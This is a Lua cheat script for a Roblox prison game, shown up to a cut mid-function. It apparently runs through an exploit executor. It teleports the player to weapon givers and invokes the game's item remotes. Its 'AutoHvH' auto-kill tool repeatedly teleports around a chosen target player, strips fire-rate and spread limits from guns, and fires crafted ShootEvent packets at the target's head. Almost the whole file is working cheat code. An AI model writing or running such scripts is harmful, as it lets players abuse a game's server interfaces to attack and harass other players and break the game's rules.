--!nolint unused_variable
local loop = false
local Players = game:GetService("Players")
local MarketplaceService = game:GetService("MarketplaceService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Workspace = game:GetService("Workspace")

local player = Players.LocalPlayer
player.ReplicationFocus=workspace
local items = {
    m4a1 = {name = "M4A1", path = {"Prison_ITEMS", "giver", "M4A1", "Mesh"}, positions = {Vector3.new(848, 92, 2228)}, passId = 643697197},
    reming = {name = "Remington 870", path = {"Prison_ITEMS", "giver", "Remington 870", "Meshes/r870_2"}, positions = {Vector3.new(819, 92, 2228)}},
    fal = {name = "FAL", path = {"Prison_ITEMS", "giver", "FAL", "Mesh"}, positions = {Vector3.new(-898, 86, 2047)}, passId = 1443271},
    ak = {name = "AK-47", path = {"Prison_ITEMS", "giver", "AK-47", "Meshes/AK47_7"}, positions = {Vector3.new(-931, 87, 2039)}},
    revolver = {name = "Revolver", path = {"Prison_ITEMS", "giver", "Revolver", "Meshes/revolver (3)"}, positions = {Vector3.new(832, 101, 2229), Vector3.new(-916, 94, 2038)}, passId = 699360089},
    m700 = {name = "M700", path = {"Prison_ITEMS", "giver", "M700", "model1"}, positions = {Vector3.new(832, 101, 2229), Vector3.new(-916, 94, 2038)}, passId = 699360089},
    mp5 = {name = "MP5", path = {"Prison_ITEMS", "giver", "MP5", "Meshes/MP5 (2)"}, positions = {Vector3.new(819, 92, 2228)}},
    armorysniper = {name = "Light Vest", path = {"Prison_ITEMS", "clothes", "Light Vest", "Torso"}, positions = {Vector3.new(831, 90, 2225)}, passId = 699360089, wear = true},
    armoryriot = {name = "Riot Police", path = {"Prison_ITEMS", "clothes", "Riot Police", "Torso"}, positions = {Vector3.new(848, 92, 2228)}, passId = 643697197, team = "Guards", wear = true},
    mafia = {name = "Mafia Vest", path = {"Prison_ITEMS", "clothes", "Mafia", "Meshes/vest (7)"}, positions = {Vector3.new(-898, 86, 2047)}, passId = 1443271, team = "Criminals", wear = true},
}

local aliases = {
    m4 = "m4a1", m4a1 = "m4a1",
    reming = "reming", remington = "reming", shotgun = "reming",
    fal = "fal", ak = "ak", ak47 = "ak", ["ak-47"] = "ak", mp5 = "mp5",
    rev = "revolver", revolver = "revolver", m700 = "m700", sniper = "m700",
    armorysniper = "armorysniper", armoryriot = "armoryriot", mafia = "mafia",
    lx1 = "lx1", lx2 = "lx2", lx3 = "lx3", lx4 = "lx4", lx5 = "lx5",
}

local loadouts = {
    lx1 = {{item = "m4a1"}, {item = "reming"}},
    lx2 = {{item = "mp5"}, {item = "reming"}},
    lx3 = {{item = "ak"}, {item = "reming", position = Vector3.new(-936, 89, 2036)}},
    lx4 = {{item = "fal"}, {item = "reming"}},
    lx5 = {{item = "fal"}, {item = "m4a1"}},
}

local primaryWeapons = {
    M4A1 = true, ["Remington 870"] = true, MP5 = true,
    M700 = true, ["AK-47"] = true, FAL = true,
}

local busy = false

local function hasTool(name)
    local backpack = player:FindFirstChildOfClass("Backpack")
    local character = player.Character
    return (backpack and backpack:FindFirstChild(name)) or (character and character:FindFirstChild(name))
end

local function hasPrimaryWeapon()
    for name in pairs(primaryWeapons) do
        if hasTool(name) then
            return true
        end
    end
    return false
end

local function resolvePath(path)
    local instance = Workspace
    for _, name in ipairs(path) do
        instance = instance:FindFirstChild(name)
        if not instance then
            return nil
        end
    end
    return instance
end

local function getguns(name)
    local key = aliases[tostring(name or ""):lower():gsub("^%s+", ""):gsub("%s+$", "")]
    if not key then
        return false, "use m4a1/reming/fal/ak/revolver/m700/armorySniper/armoryriot/mafia/lx1/lx2/lx3"
    end
    if busy then
        return false, "weapon operation already running"
    end

    local loadout = loadouts[key]
    if loadout and hasPrimaryWeapon() then
        return false, "too many primary guns"
    end
    local requests = loadout or {{item = key}}
    local character = player.Character
    local humanoid = character and character:FindFirstChildOfClass("Humanoid")
    local root = character and character:FindFirstChild("HumanoidRootPart")
    if not humanoid or humanoid.Health <= 0 or not root then
        return false, "character is not alive"
    end

    busy = true
    local originalCFrame = root.CFrame
    local platform
    local ok, success, message = pcall(function()
        local remotes = ReplicatedStorage:FindFirstChild("Remotes")
        local remote = remotes and remotes:FindFirstChild("InteractWithItem")
        if not remote then
            return false, "InteractWithItem remote not found"
        end

        for _, request in ipairs(requests) do
            local item = items[request.item]
            if item.passId then
                local passOk, ownsPass = pcall(MarketplaceService.UserOwnsGamePassAsync, MarketplaceService, player.UserId, item.passId)
                if not passOk or not ownsPass then
                    return false, "game pass required for " .. item.name
                end
            end
            if item.team and player.Team and player.Team.Name ~= item.team then
                return false, "need team " .. item.team
            end
            local target = resolvePath(item.path)
            if not target then
                return false, "pickup not found for " .. item.name
            end
            if player.Character ~= character or humanoid.Health <= 0 or root.Parent ~= character then
                return false, "character died or changed"
            end

            local position = request.position or item.positions[1]
            if not request.position then
                for _, candidate in ipairs(item.positions) do
                    if (root.Position - candidate).Magnitude < (root.Position - position).Magnitude then
                        position = candidate
                    end
                end
            end
            platform = Instance.new("Part")
            platform.Size = Vector3.new(4, 1, 4)
            platform.Position = position - Vector3.new(0, 3.5, 0)
            platform.Anchored = true
            platform.Transparency = 0.5
            platform.Locked = true
            platform.Parent = Workspace
            root.CFrame = CFrame.new(position)
            task.wait(0.25)

            if item.wear or not hasTool(item.name) then
                remote:InvokeServer(target)
            end
            if item.wear then
                task.wait(1)
            else
                local deadline = os.clock() + 6
                while not hasTool(item.name) and os.clock() < deadline do
                    if player.Character ~= character or humanoid.Health <= 0 or root.Parent ~= character then
                        return false, "character died or changed"
                    end
                    task.wait(0.05)
                end
                if not hasTool(item.name) then
                    return false, "could not confirm " .. item.name
                end
            end
            platform:Destroy()
            platform = nil
        end
        return true, "completed"
    end)

    if platform then
        platform:Destroy()
    end
    if player.Character == character and root.Parent == character and humanoid.Health > 0 then
        root.CFrame = originalCFrame
    end
    busy = false
    if not ok then
        return false, tostring(success)
    end
    return success, message
end
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local StarterGui = game:GetService("StarterGui")
local localPlayer = Players.LocalPlayer

local CONFIG = {
    TP_INTERVAL = 0.025,
    TP_RADIUS = 2.85,
    TP_POINTS = 8,
    TP_Y_OFFSET = 0.15,
    PICKUP_INTERVAL = 3.5,
    RELOAD_INTERVAL = 2.5,
    AVOID_FORCEFIELD = true,
    FORCEFIELD_ROAM_INTERVAL = 0,
    ROAM_MIN = Vector3.new(-640, 70, 1071),
    ROAM_MAX = Vector3.new(54, 129, 2528),
    ROAM_GRID_X = 8,
    ROAM_GRID_Y = 4,
    ROAM_GRID_Z = 16,

    UNDER_MIN_X = -471,
    UNDER_MAX_X = 157,
    UNDER_MIN_Z = 1538,
    UNDER_MAX_Z = 2483,
    UNDER_Y = 3,
    UNDER_GRID_X = 20,
    UNDER_GRID_Z = 25,

    LOADOUT_ENSURE_INTERVAL = 2.0,

    SHOT_INTERVAL = 0.020,
    MAX_CATCHUP_SHOTS = 8,
    FIRE_RETRY_COUNT = 3,
    FIRE_ACTIVATE_FALLBACK = true,
}

local LOCAL_PROTECTION_ZONE = {
    MIN_X = 482,
    MAX_X = 1069,
    MIN_Z = 2058,
    MAX_Z = 2603,
}

local env = _G
if type(getgenv) == "function" then
    local ok, value = pcall(getgenv)
    if ok and type(value) == "table" then env = value end
end

local state = {
    active = false,
    target = nil,
    origin = nil,
    originCharacter = nil,
    connection = nil,
    startTime = 0,
    lastShot = 0,
    lastTp = -math.huge,
    lastForcefieldRoam = -math.huge,
    tpIndex = 0,
    teleports = 0,
    lastPickup = -math.huge,
    lastReload = -math.huge,
    status = "Ready",
    shots = 0,
    stopSerial = 0,
    localProtectionWait = false,
    lastLoadoutEnsure = -math.huge,
    loadoutEnsureBusy = false,
    failedLoadout = nil,
    fireElapsed = 0,
    respawnLoadoutBusy = false,
    gunNoLimitWasEnabled = false,
    gunNoLimitOwned = false,
    consecutiveFireFails = 0,
    targetWasAlive = false,
    reloadAllBusy = false,
}

local function notify(msg, duration)
    print("[AutoHvH] " .. tostring(msg))
    pcall(function()
        StarterGui:SetCore("SendNotification", {
            Title = "AutoHvH",
            Text = tostring(msg),
            Duration = duration or 3,
        })
    end)
end

local function setStatus(s)
    if state.status ~= s then
        state.status = s
        print("[AutoHvH] Status: " .. s)
    end
end

local function getCharacterParts(player)
    local character = player and player.Character
    if not character then return nil end
    local root = character:FindFirstChild("HumanoidRootPart")
    local humanoid = character:FindFirstChildOfClass("Humanoid")
    local head = character:FindFirstChild("Head")
    return character, root, humanoid, head
end

local PROTECTION_NAMES = {
    "Invulnerable", "Invincible", "Protected", "Protection",
    "Safe", "SafeZone", "SpawnProtection", "SpawnProtected",
}

local function sameTeam(player)
    return player
        and localPlayer.Team ~= nil
        and player.Team ~= nil
        and player.Team == localPlayer.Team
end

local function isInsideLocalProtectionZone(root)
    if not root then return false end
    local p = root.Position
    return p.X >= LOCAL_PROTECTION_ZONE.MIN_X
        and p.X <= LOCAL_PROTECTION_ZONE.MAX_X
        and p.Z >= LOCAL_PROTECTION_ZONE.MIN_Z
        and p.Z <= LOCAL_PROTECTION_ZONE.MAX_Z
end

local function hasLocalForceField(character)
    return character and character:FindFirstChildOfClass("ForceField") ~= nil
end

local function shouldWaitForLocalProtection(character, root)
    return isInsideLocalProtectionZone(root) and hasLocalForceField(character)
end

local function hasGenericProtectionMarker(player, character, humanoid)
    for _, name in ipairs(PROTECTION_NAMES) do
        if player and player:GetAttribute(name) == true then return true, name end
        if character and character:GetAttribute(name) == true then return true, name end
        if humanoid and humanoid:GetAttribute(name) == true then return true, name end
        local marker = character and character:FindFirstChild(name, true)
        if marker and marker:IsA("BoolValue") and marker.Value == true then
            return true, name
        end
    end
    return false
end

local function getTargetBlockReason(player, character, root, humanoid, head)
    if not character or not root or not humanoid or not head or humanoid.Health <= 0 then
        return "DEAD / RESPAWN"
    end
    if CONFIG.AVOID_FORCEFIELD and character:FindFirstChildOfClass("ForceField") then
        return "FORCEFIELD"
    end
    local seat = humanoid.SeatPart
    if seat and seat:IsA("VehicleSeat") then
        local Car = seat.Parent
        local Passenger = Car:FindFirstChildWhichIsA("Seat")
        local Character = localPlayer.Character
        local Humanoid = Character and Character:FindFirstChild("Humanoid")
        if Humanoid then
            Humanoid.Position = Passenger.Position
            Humanoid:Sit(Passenger)
            Humanoid:LoadAnimation("rbxassetid://5918726674"):Play(0.1)
            task.wait(0.45)
            Humanoid.Sit = false
            Humanoid.Health = 0
            Humanoid:Destroy()
        end
        return "VEHICLE SEAT"
    end
    local protected, markerName = hasGenericProtectionMarker(player, character, humanoid)
    if protected then
        return "PROTECTED: " .. tostring(markerName)
    end

    return nil
end

local function resolvePlayer(raw)
    local query = tostring(raw or ""):lower():gsub("^%s+", ""):gsub("%s+$", ""):gsub("^@", "")
    if query == "" then return nil, "Specify a player: :hi username" end
    local choices = {}
    for _, player in ipairs(Players:GetPlayers()) do
        if player ~= localPlayer then
            if player.Name:lower() == query then return player end
            if player.DisplayName:lower() == query then return player end
            if player.Name:lower():sub(1, #query) == query
                or player.DisplayName:lower():sub(1, #query) == query then
                table.insert(choices, player)
            end
        end
    end
    if #choices == 1 then return choices[1] end
    if #choices > 1 then return nil, "Multiple players match. Use the exact username." end
    return nil, "Player not found."
end

local GUN_NAMES = {
    ["AK-47"] = true, ["M4A1"] = true, ["M9"] = true,
    ["Remington 870"] = true, ["MP5"] = true, ["FAL"] = true,
    ["Revolver"] = true, ["M700"] = true, ["Sniper"] = true,
}

local function isGun(tool)
    return tool and tool:IsA("Tool") and (
        tool:GetAttribute("ToolType") == "Gun"
        or GUN_NAMES[tool.Name] == true
        or tool:FindFirstChild("GunStates") ~= nil
    )
end

local gunNoLimitValues = {
    AutoFire = true,
    FireRate = 0.020,
    SpreadRadius = 0,
}
local gunOriginals = setmetatable({}, {__mode = "k"})

local function applyGunNoLimit(tool)
    if not isGun(tool) then return false end
    if not gunOriginals[tool] then
        local original = {}
        for name in pairs(gunNoLimitValues) do
            original[name] = tool:GetAttribute(name)
        end
        gunOriginals[tool] = original
    end
    for name, value in pairs(gunNoLimitValues) do
        pcall(function() tool:SetAttribute(name, value) end)
    end
    return true
end

local function forceGunNoLimitAll()
    local character = localPlayer.Character
    local backpack = localPlayer:FindFirstChildOfClass("Backpack")

    for _, holder in ipairs({character, backpack}) do
        if holder then
            for _, item in ipairs(holder:GetChildren()) do
                if isGun(item) then
                    applyGunNoLimit(item)
                end
            end
        end
    end
end

local function syncRealGunNoLimit()
    local realAvailable = type(laserCommand) == "function"
    if realAvailable then
        if laserEnabled ~= true then
            pcall(laserCommand, "on", true)
        end
        if type(applyLaserToAll) == "function" then
            pcall(applyLaserToAll)
        end
    elseif type(run_command) == "function" then
        pcall(run_command, ".gunnolimite on", "api")
    end

    forceGunNoLimitAll()
    return realAvailable or type(run_command) == "function"
end

local function restoreGunNoLimit()
    for tool, original in pairs(gunOriginals) do
        if tool and tool.Parent then
            for name in pairs(gunNoLimitValues) do
                pcall(function() tool:SetAttribute(name, original[name]) end)
            end
        end
        gunOriginals[tool] = nil
    end
end

local TP_OFFSETS = {
    Vector2.new(-1.00,  0.00),
    Vector2.new( 1.00,  0.00),
    Vector2.new( 0.00, -1.00),
    Vector2.new( 0.00,  1.00),
    Vector2.new(-0.72, -0.72),
    Vector2.new( 0.72,  0.72),
    Vector2.new( 0.72, -0.72),
    Vector2.new(-0.72,  0.72),
}


local ROAM_X = CONFIG.ROAM_GRID_X
local ROAM_Y = CONFIG.ROAM_GRID_Y
local ROAM_Z = CONFIG.ROAM_GRID_Z
local ROAM_CELL_COUNT = ROAM_X * ROAM_Y * ROAM_Z
local ROAM_JUMP = 251
local roamIndex = math.random(0, ROAM_CELL_COUNT - 1)

local UNDER_X = CONFIG.UNDER_GRID_X
local UNDER_Z = CONFIG.UNDER_GRID_Z
local UNDER_CELL_COUNT = UNDER_X * UNDER_Z
local UNDER_JUMP = 237
local underIndex = math.random(0, UNDER_CELL_COUNT - 1)

local roamRng = Random.new()
local roamUseUndermap = false

local function roamUpperPointFromIndex(index)
    local linear = index % ROAM_CELL_COUNT
    local ix = linear % ROAM_X
    local iy = math.floor(linear / ROAM_X) % ROAM_Y
    local iz = math.floor(linear / (ROAM_X * ROAM_Y)) % ROAM_Z

    local minV = CONFIG.ROAM_MIN
    local maxV = CONFIG.ROAM_MAX
    local size = maxV - minV
    local cellX = size.X / ROAM_X
    local cellY = size.Y / ROAM_Y
    local cellZ = size.Z / ROAM_Z

    return Vector3.new(
        minV.X + (ix + roamRng:NextNumber()) * cellX,
        minV.Y + (iy + roamRng:NextNumber()) * cellY,
        minV.Z + (iz + roamRng:NextNumber()) * cellZ
    )
end

local function roamUndermapPointFromIndex(index)
    local linear = index % UNDER_CELL_COUNT
    local ix = linear % UNDER_X
    local iz = math.floor(linear / UNDER_X) % UNDER_Z

    local sizeX = CONFIG.UNDER_MAX_X - CONFIG.UNDER_MIN_X
    local sizeZ = CONFIG.UNDER_MAX_Z - CONFIG.UNDER_MIN_Z
    local cellX = sizeX / UNDER_X
    local cellZ = sizeZ / UNDER_Z

    return Vector3.new(
        CONFIG.UNDER_MIN_X + (ix + roamRng:NextNumber()) * cellX,
        CONFIG.UNDER_Y + roamRng:NextNumber(-0.35, 0.35),
        CONFIG.UNDER_MIN_Z + (iz + roamRng:NextNumber()) * cellZ
    )
end

local function roamMapDuringForcefield(root)
    local now = os.clock()
    if CONFIG.FORCEFIELD_ROAM_INTERVAL > 0
        and now - state.lastForcefieldRoam < CONFIG.FORCEFIELD_ROAM_INTERVAL then
        return false
    end
    state.lastForcefieldRoam = now

    roamUseUndermap = not roamUseUndermap
    local destination
    if roamUseUndermap then
        underIndex = (underIndex + UNDER_JUMP) % UNDER_CELL_COUNT
        destination = roamUndermapPointFromIndex(underIndex)
    else
        roamIndex = (roamIndex + ROAM_JUMP) % ROAM_CELL_COUNT
        destination = roamUpperPointFromIndex(roamIndex)
    end

    local rotationOnly = root.CFrame - root.CFrame.Position
    root.AssemblyLinearVelocity = Vector3.zero
    root.AssemblyAngularVelocity = Vector3.zero
    root.CFrame = CFrame.new(destination) * rotationOnly
    root.AssemblyLinearVelocity = Vector3.zero
    root.AssemblyAngularVelocity = Vector3.zero
    state.teleports += 1
    return true
end

local function teleportAroundTarget(root, targetRoot, head)
    local now = os.clock()
    if now - state.lastTp < CONFIG.TP_INTERVAL then return false end
    state.lastTp = now

    local pointIndex = (state.tpIndex % CONFIG.TP_POINTS) + 1
    local offset = TP_OFFSETS[pointIndex]
    state.tpIndex += 1

    local right = targetRoot.CFrame.RightVector
    local forward = targetRoot.CFrame.LookVector
    local center = head.Position + Vector3.new(0, CONFIG.TP_Y_OFFSET, 0)

    local horizontal =
        right * (offset.X * CONFIG.TP_RADIUS)
        + forward * (-offset.Y * CONFIG.TP_RADIUS)

    local destination = center + horizontal

    local rotationOnly = root.CFrame - root.CFrame.Position
    root.AssemblyLinearVelocity = Vector3.zero
    root.AssemblyAngularVelocity = Vector3.zero
    root.CFrame = CFrame.new(destination) * rotationOnly
    root.AssemblyLinearVelocity = Vector3.zero
    root.AssemblyAngularVelocity = Vector3.zero

    state.teleports += 1
    return true, pointIndex
end

local function findGun()
    local character = localPlayer.Character
    local backpack = localPlayer:FindFirstChildOfClass("Backpack")
    local best, score = nil, -1
    for _, parent in ipairs({character, backpack}) do
        if parent then
            for _, tool in ipairs(parent:GetChildren()) do
                if isGun(tool) then
                    local preferred = ({["AK-47"] = 5, ["M4A1"] = 4, ["MP5"] = 3,
                        ["Remington 870"] = 2, ["M9"] = 1})[tool.Name] or 0
                    local ammo = tonumber(tool:GetAttribute("Local_CurrentAmmo"))
                        or tonumber(tool:GetAttribute("CurrentAmmo"))
                    local value = preferred + (ammo and ammo > 0 and 5 or 0)
                    if value > score then best, score = tool, value end
                end
            end
        end
    end
    return best
end

local function hasToolNamed(name)
    local character = localPlayer.Character
    local backpack = localPlayer:FindFirstChildOfClass("Backpack")
    for _, parent in ipairs({character, backpack}) do
        if parent and parent:FindFirstChild(name) then
            return true
        end
    end
    return false
end

local function prepareLoadout()
    for _, request in ipairs({{name = "MP5", key = "mp5"}, {name = "Remington 870", key = "reming"}}) do
        if not hasToolNamed(request.name) then
            local ok, message = getguns(request.key)
            if not ok then return false, message end
        end
    end
    return true
end

local function ensureLoadout()
    local hasMp5 = hasToolNamed("MP5")
    local hasRemington = hasToolNamed("Remington 870")
    if state.loadoutEnsureBusy or (hasMp5 and hasRemington) then return end
    local loadoutState = tostring(hasMp5) .. ":" .. tostring(hasRemington)
    if state.failedLoadout == loadoutState then return end
    local now = os.clock()
    if now - state.lastLoadoutEnsure < CONFIG.LOADOUT_ENSURE_INTERVAL then return end
    state.lastLoadoutEnsure = now
    state.loadoutEnsureBusy = true
    local serial = state.stopSerial
    local character = localPlayer.Character
    task.spawn(function()
        local callOk, completed, message = pcall(prepareLoadout)
        if serial ~= state.stopSerial or not state.active or localPlayer.Character ~= character then
            return
        end
        state.loadoutEnsureBusy = false
        if not callOk or not completed then
            state.failedLoadout = tostring(hasToolNamed("MP5")) .. ":" .. tostring(hasToolNamed("Remington 870"))
            local reason = tostring(callOk and message or completed)
            setStatus("LOADOUT INCOMPLETE: " .. reason)
            notify("Loadout recovery failed: " .. reason, 5)
        else
            state.failedLoadout = nil
        end
    end)
end

local function muzzlePosition(tool, fallback)
    local muzzle = tool:FindFirstChild("Muzzle", true)
    if muzzle then
        if muzzle:IsA("BasePart") then return muzzle.Position end
        if muzzle:IsA("Attachment") then return muzzle.WorldPosition end
    end
    local handle = tool:FindFirstChild("Handle")
    if handle and handle:IsA("BasePart") then return handle.Position end
    return fallback
end

local function reloadIfNeeded(tool)
    local ammo = tonumber(tool:GetAttribute("Local_CurrentAmmo"))
        or tonumber(tool:GetAttribute("CurrentAmmo"))
    if ammo == nil or ammo > 0 then return false end
    local now = os.clock()
    if now - state.lastReload >= CONFIG.RELOAD_INTERVAL then
        state.lastReload = now
        local group = ReplicatedStorage:FindFirstChild("GunRemotes")
        local reload = group and group:FindFirstChild("FuncReload")
        if reload and reload:IsA("RemoteFunction") then
            task.spawn(function()
                local ok, err = pcall(function() reload:InvokeServer() end)
                if not ok then warn("[AutoHvH] Reload:", err) end
            end)
        end
    end
    setStatus("OUT OF AMMO: reloading...")
    return true
end

local function reloadAllWeaponsAfterTargetDeath()
    if state.reloadAllBusy or not state.active then return false end

    local character = localPlayer.Character
    local humanoid = character and character:FindFirstChildOfClass("Humanoid")
    local backpack = localPlayer:FindFirstChildOfClass("Backpack")
    if not character or not humanoid or humanoid.Health <= 0 then return false end

    local guns, seen = {}, {}
    for _, holder in ipairs({character, backpack}) do
        if holder then
            for _, item in ipairs(holder:GetChildren()) do
                if isGun(item) and not seen[item] then
                    seen[item] = true
                    table.insert(guns, item)
                end
            end
        end
    end
    if #guns == 0 then return false end

    state.reloadAllBusy = true
    state.fireElapsed = 0
    local serial = state.stopSerial
    syncRealGunNoLimit()
    setStatus("TARGET DOWN: RELOADING ALL WEAPONS")

    task.spawn(function()
        local longestReload = 0
        local requested = 0
        local group = ReplicatedStorage:FindFirstChild("GunRemotes")
        local reloadRemote = group and group:FindFirstChild("FuncReload")

        for _, tool in ipairs(guns) do
            if serial ~= state.stopSerial or not state.active then break end
            if tool and tool.Parent and isGun(tool) then
                local attributes = tool:GetAttributes()
                local behavior = attributes.Behavior
                local ammo = tonumber(attributes.Local_CurrentAmmo)
                    or tonumber(attributes.CurrentAmmo) or 0
                local maxAmmo = tonumber(attributes.MaxAmmo)
                local desiredAmmo = behavior == "Sniper" and 1 or maxAmmo
                local needsReload = desiredAmmo ~= nil and ammo < desiredAmmo

                if needsReload then
                    pcall(function() humanoid:EquipTool(tool) end)
                    task.wait(0.045)
                    applyGunNoLimit(tool)

                    local reloadTime = math.max(0.15, tonumber(attributes.ReloadTime) or 2)
                    longestReload = math.max(longestReload, reloadTime)
                    requested += 1

                    if type(ReloadGunInBackground) == "function" then
                        task.spawn(function()
                            pcall(ReloadGunInBackground, tool)
                        end)
                    elseif reloadRemote and reloadRemote:IsA("RemoteFunction") then
                        local currentSession = tonumber(tool:GetAttribute("Local_ReloadSession")) or 0
                        if currentSession <= 0 then
                            local stamp = tick()
                            pcall(function() tool:SetAttribute("Local_ReloadSession", stamp) end)
                            task.spawn(function()
                                local ok, err = pcall(function() reloadRemote:InvokeServer() end)
                                if not ok then warn("[AutoHvH] Reload all:", err) end
                            end)
                            task.delay(reloadTime, function()
                                if serial ~= state.stopSerial or not state.active or not tool.Parent then return end
                                if tool:GetAttribute("Local_ReloadSession") == stamp then
                                    local fill = behavior == "Sniper" and 1 or maxAmmo
                                    if fill then pcall(function() tool:SetAttribute("Local_CurrentAmmo", fill) end) end
                                    pcall(function() tool:SetAttribute("Local_ReloadSession", 0) end)
                                end
                                applyGunNoLimit(tool)
                            end)
                        end
                    end

                    task.wait(0.075)
                else
                    applyGunNoLimit(tool)
                end
            end
        end

        if requested > 0 then
            task.wait(longestReload + 0.10)
        end

        if serial == state.stopSerial and state.active then
            syncRealGunNoLimit()
            state.reloadAllBusy = false
            setStatus(requested > 0
                and ("TARGET DOWN: ALL WEAPONS RELOADED (" .. tostring(requested) .. ")")
                or "TARGET DOWN: ALL WEAPONS ALREADY FULL")
        end
    end)

    return true
end

local function getInvisibleRageAim(tool, target, myRoot)
    if not tool or not target or not myRoot or not target.Parent then
        return nil, nil, nil, "Target or weapon is missing"
    end

    local targetCharacter = target.Character
    local targetHumanoid = targetCharacter and targetCharacter:FindFirstChildOfClass("Humanoid")
    local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")
    if not targetCharacter or not targetHumanoid or targetHumanoid.Health <= 0 or not targetRoot then
        return nil, nil, nil, "Target is dead or respawning"
    end

    if targetCharacter:FindFirstChildOfClass("ForceField") then
        return nil, nil, nil, "Target has ForceField protection"
    end

    local localCharacter = localPlayer.Character
    local origin = muzzlePosition(tool, myRoot.Position)
    local rayParams = RaycastParams.new()
    rayParams.FilterType = Enum.RaycastFilterType.Exclude
    rayParams.FilterDescendantsInstances = {localCharacter, tool}

    local fallbackPart = nil
    for _, partName in ipairs({"Head", "UpperTorso", "Torso", "HumanoidRootPart"}) do
        local part = targetCharacter:FindFirstChild(partName)
        if part and part:IsA("BasePart") then
            fallbackPart = fallbackPart or part
            local delta = part.Position - origin
            if delta.Magnitude > 0.01 then
                local obstruction = workspace:Raycast(origin, delta, rayParams)
                if not obstruction or obstruction.Instance:IsDescendantOf(targetCharacter) then
                    return part, targetRoot, origin, nil
                end
            end
        end
    end

    if fallbackPart then
        return fallbackPart, targetRoot, origin, nil
    end
    return nil, targetRoot, origin, "Invisible Ragebot could not find a target part"
end

local function getPlayerListKillTool()
    local bestTool = nil
    local bestScore = -math.huge
    local character = localPlayer.Character
    local backpack = localPlayer:FindFirstChildOfClass("Backpack")

    for _, holder in ipairs({backpack, character}) do
        if holder then
            for _, item in ipairs(holder:GetChildren()) do
                if isGun(item) then
                    local ammo = tonumber(item:GetAttribute("Local_CurrentAmmo"))
                        or tonumber(item:GetAttribute("CurrentAmmo")) or 0
                    local reloadSession = tonumber(item:GetAttribute("Local_ReloadSession")) or 0
                    local damage = tonumber(item:GetAttribute("Damage")) or 10
                    if ammo > 0 and reloadSession <= 0 then
                        local score = damage * ammo
                        if score > bestScore then
                            bestScore = score
                            bestTool = item
                        end
                    end
                end
            end
        end
    end

    return bestTool
end

local function getReliableShotOrigin(tool, fallbackPosition)
    if not tool then return fallbackPosition end

    local muzzle = tool:FindFirstChild("Muzzle", true)
    if muzzle then
        if muzzle:IsA("Attachment") then return muzzle.WorldPosition end
        if muzzle:IsA("BasePart") then return muzzle.Position end
    end

    local handle = tool:FindFirstChild("Handle", true)
    if handle and handle:IsA("BasePart") then return handle.Position end

    for _, obj in ipairs(tool:GetDescendants()) do
        if obj:IsA("BasePart") then return obj.Position end
    end

    return fallbackPosition
end

local function getPlayerListDirectAim(tool, target)
    local targetCharacter = target and target.Character
    local targetRoot = targetCharacter and targetCharacter:FindFirstChild("HumanoidRootPart")
    local localRoot = localPlayer.Character and localPlayer.Character:FindFirstChild("HumanoidRootPart")
    if not targetCharacter or not targetRoot then
        return nil, nil, nil, "PlayerList KILL: target/root missing"
    end

    local aimPart = targetCharacter:FindFirstChild("Head")
        or targetCharacter:FindFirstChild("UpperTorso")
        or targetCharacter:FindFirstChild("Torso")
        or targetRoot
    local origin = getReliableShotOrigin(tool, localRoot and localRoot.Position or targetRoot.Position)
    if not origin then
        return nil, targetRoot, nil, "PlayerList KILL: no shot origin"
    end
    return aimPart.Position, targetRoot, origin, nil
end

local function reloadPlayerListStyle(tool)
    if not tool then return end
    if type(ReloadGunInBackground) == "function" then
        task.spawn(ReloadGunInBackground, tool)
        return
    end

    local group = ReplicatedStorage:FindFirstChild("GunRemotes")
    local reload = group and group:FindFirstChild("FuncReload")
    if reload and reload:IsA("RemoteFunction") then
        task.spawn(function()
            pcall(function() reload:InvokeServer() end)
        end)
    end
end

local function firePlayerListKillStyle(tool, target)
    if not tool or not target then
        return false, "PlayerList KILL: target or weapon missing"
    end

    syncRealGunNoLimit()
    applyGunNoLimit(tool)
    if type(applyToTool) == "function" then
        pcall(applyToTool, tool)
    end

    local aimPoint, targetRoot, origin, aimError = getPlayerListDirectAim(tool, target)
    if not aimPoint or not targetRoot or not origin then
        return false, aimError or "PlayerList KILL: direct aim unavailable"
    end

    local lastError = nil
    local retries = math.max(1, tonumber(CONFIG.FIRE_RETRY_COUNT) or 3)

    for attempt = 1, retries do
        if not tool.Parent or not target.Parent then
            return false, "PlayerList KILL: tool/target unavailable"
        end

        local freshAim, freshRoot, freshOrigin = getPlayerListDirectAim(tool, target)
        if freshAim and freshRoot and freshOrigin then
            aimPoint, targetRoot, origin = freshAim, freshRoot, freshOrigin
        end

        local gunRemotes = ReplicatedStorage:FindFirstChild("GunRemotes")
        local shootEvent = gunRemotes and gunRemotes:FindFirstChild("ShootEvent")

        if shootEvent and shootEvent:IsA("RemoteEvent") then
            local pelletCount = (tool.Name:find("870") or tool:GetAttribute("Behavior") == "Shotgun") and 5 or 1
            local packet = {}
            for _ = 1, pelletCount do
                packet[#packet + 1] = {origin, aimPoint, targetRoot}
            end

            if CONFIG.FIRE_ACTIVATE_FALLBACK then
                pcall(function() tool:Activate() end)
            end

            local ok, err = pcall(function()
                shootEvent:FireServer(packet)
            end)
            if ok then
                local ammo = tonumber(tool:GetAttribute("Local_CurrentAmmo"))
                    or tonumber(tool:GetAttribute("CurrentAmmo")) or 0
                if ammo > 0 then
                    local remaining = math.max(0, ammo - 1)
                    pcall(function() tool:SetAttribute("Local_CurrentAmmo", remaining) end)
                    if remaining <= 0 then
                        reloadPlayerListStyle(tool)
                    end
                end
                return true, nil
            end
            lastError = tostring(err)
        else
            lastError = "PlayerList KILL: GunRemotes.ShootEvent unavailable"
        end

        syncRealGunNoLimit()
        local humanoid = localPlayer.Character and localPlayer.Character:FindFirstChildOfClass("Humanoid")
        if humanoid and tool.Parent ~= localPlayer.Character then
            pcall(function() humanoid:EquipTool(tool) end)
        end
    end

    if CONFIG.FIRE_ACTIVATE_FALLBACK then
        local activated = pcall(function() tool:Activate() end)
        if activated then
            return true, "GunNoLimit Tool:Activate fallback"
        end
    end

    return false, lastError or "PlayerList KILL: fire failed"
end

local function fireTrackingDue(tool, target, myRoot, dt, forceShot)
    if not tool or not target or not myRoot then
        return false, "PlayerList KILL: target or weapon missing", 0
    end

    state.fireElapsed += math.max(0, tonumber(dt) or 0)
    local sent = 0
    local lastError = nil

    if forceShot and tool.Parent and target.Parent then
        local ok, err = firePlayerListKillStyle(tool, target)
        if ok then
            sent = 1
